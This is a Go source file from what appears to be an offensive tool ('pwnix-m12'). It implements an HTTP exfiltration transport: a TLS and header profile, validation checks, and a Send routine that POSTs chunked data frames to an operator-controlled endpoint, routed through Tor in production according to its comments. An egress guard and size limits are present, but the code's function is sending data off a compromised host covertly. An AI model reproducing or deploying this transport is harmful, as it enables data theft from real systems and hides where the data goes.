package exfil

import (
	"context"
	"errors"
	"fmt"
	"strings"
)

// HTTPProfile is the bounded header/TLS profile for HTTP(S) real exfil.
type HTTPProfile struct {
	UserAgent     string   `json:"user_agent"`
	TLSMinVersion string   `json:"tls_min_version"`
	ALPN          []string `json:"alpn"`
	HTTP2         bool     `json:"http2"`
}

func DefaultHTTPProfile() HTTPProfile {
	return HTTPProfile{UserAgent: "pwnix-m12-exfil/1", TLSMinVersion: "1.3", ALPN: []string{"h2", "http/1.1"}, HTTP2: true}
}

func (p HTTPProfile) Validate() error {
	if p.UserAgent == "" || len(p.UserAgent) > 128 || strings.ContainsAny(p.UserAgent, "\x00\r\n") {
		return errors.New("exfil: invalid HTTP user agent")
	}
	if p.TLSMinVersion != "1.3" && p.TLSMinVersion != "1.2" {
		return errors.New("exfil: HTTP TLS min version must be 1.2 or 1.3")
	}
	if len(p.ALPN) == 0 || len(p.ALPN) > 4 {
		return errors.New("exfil: HTTP ALPN is invalid")
	}
	for _, a := range p.ALPN {
		if a != "h2" && a != "http/1.1" {
			return errors.New("exfil: HTTP ALPN protocol unsupported")
		}
	}
	if p.HTTP2 && !containsString(p.ALPN, "h2") {
		return errors.New("exfil: HTTP2 requires h2 ALPN")
	}
	return nil
}

func containsString(list []string, want string) bool {
	for _, item := range list {
		if item == want {
			return true
		}
	}
	return false
}

// HTTPRequestSpec is the bounded request handed to an injected HTTP doer.
// Production wiring uses a Tor-only RoundTripper; tests use an in-process
// fake listener handler with no network dial.
type HTTPRequestSpec struct {
	Method          string
	URL             string
	Headers         map[string]string
	Body            []byte
	Profile         HTTPProfile
	ReuseConnection bool
}

type HTTPResponseSpec struct {
	StatusCode int
	Body       []byte
}

type HTTPDoer interface {
	DoHTTP(ctx context.Context, req HTTPRequestSpec) (HTTPResponseSpec, error)
}

type HTTPTransport struct {
	Guard   EgressGuard
	Doer    HTTPDoer
	Profile HTTPProfile
}

func NewHTTPTransport(guard EgressGuard, doer HTTPDoer, profile HTTPProfile) (*HTTPTransport, error) {
	if guard == nil || doer == nil {
		return nil, errors.New("exfil: HTTP transport requires guard and doer")
	}
	if profile.UserAgent == "" {
		profile = DefaultHTTPProfile()
	}
	if err := profile.Validate(); err != nil {
		return nil, err
	}
	return &HTTPTransport{Guard: guard, Doer: doer, Profile: profile}, nil
}

func (t *HTTPTransport) Send(ctx context.Context, dest OperatorDestination, jobID string, chunkIndex int, frame []byte, reuseConn bool) error {
	if t == nil || t.Guard == nil || t.Doer == nil {
		return errors.New("exfil: HTTP transport is not configured")
	}
	if err := checkEgressGuard(ctx, t.Guard); err != nil {
		return err
	}
	if dest.Channel != ChannelHTTP {
		return ErrDestinationUnknown
	}
	endpoint, ok := validOperatorEndpoint(dest.Endpoint)
	if !ok {
		return ErrDestinationUnknown
	}
	if len(frame) == 0 || len(frame) > maxTransferFrameBytes {
		return ErrExfilSize
	}
	url := strings.TrimRight(endpoint, "/")
	if dest.Path != "" {
		url += "/" + strings.TrimLeft(dest.Path, "/")
	}
	headers := map[string]string{
		"Content-Type":  "application/octet-stream",
		"User-Agent":    t.Profile.UserAgent,
		"Accept":        "application/json",
		"Cache-Control": "no-store",
	}
	if reuseConn {
		headers["Connection"] = "keep-alive"
	} else {
		headers["Connection"] = "close"
	}
	resp, err := t.Doer.DoHTTP(ctx, HTTPRequestSpec{
		Method: "POST", URL: url, Headers: headers, Body: frame,
		Profile: t.Profile, ReuseConnection: reuseConn,
	})
	if err != nil {
		return err
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("%w: http status %d", ErrTransportStatus, resp.StatusCode)
	}
	return nil
}
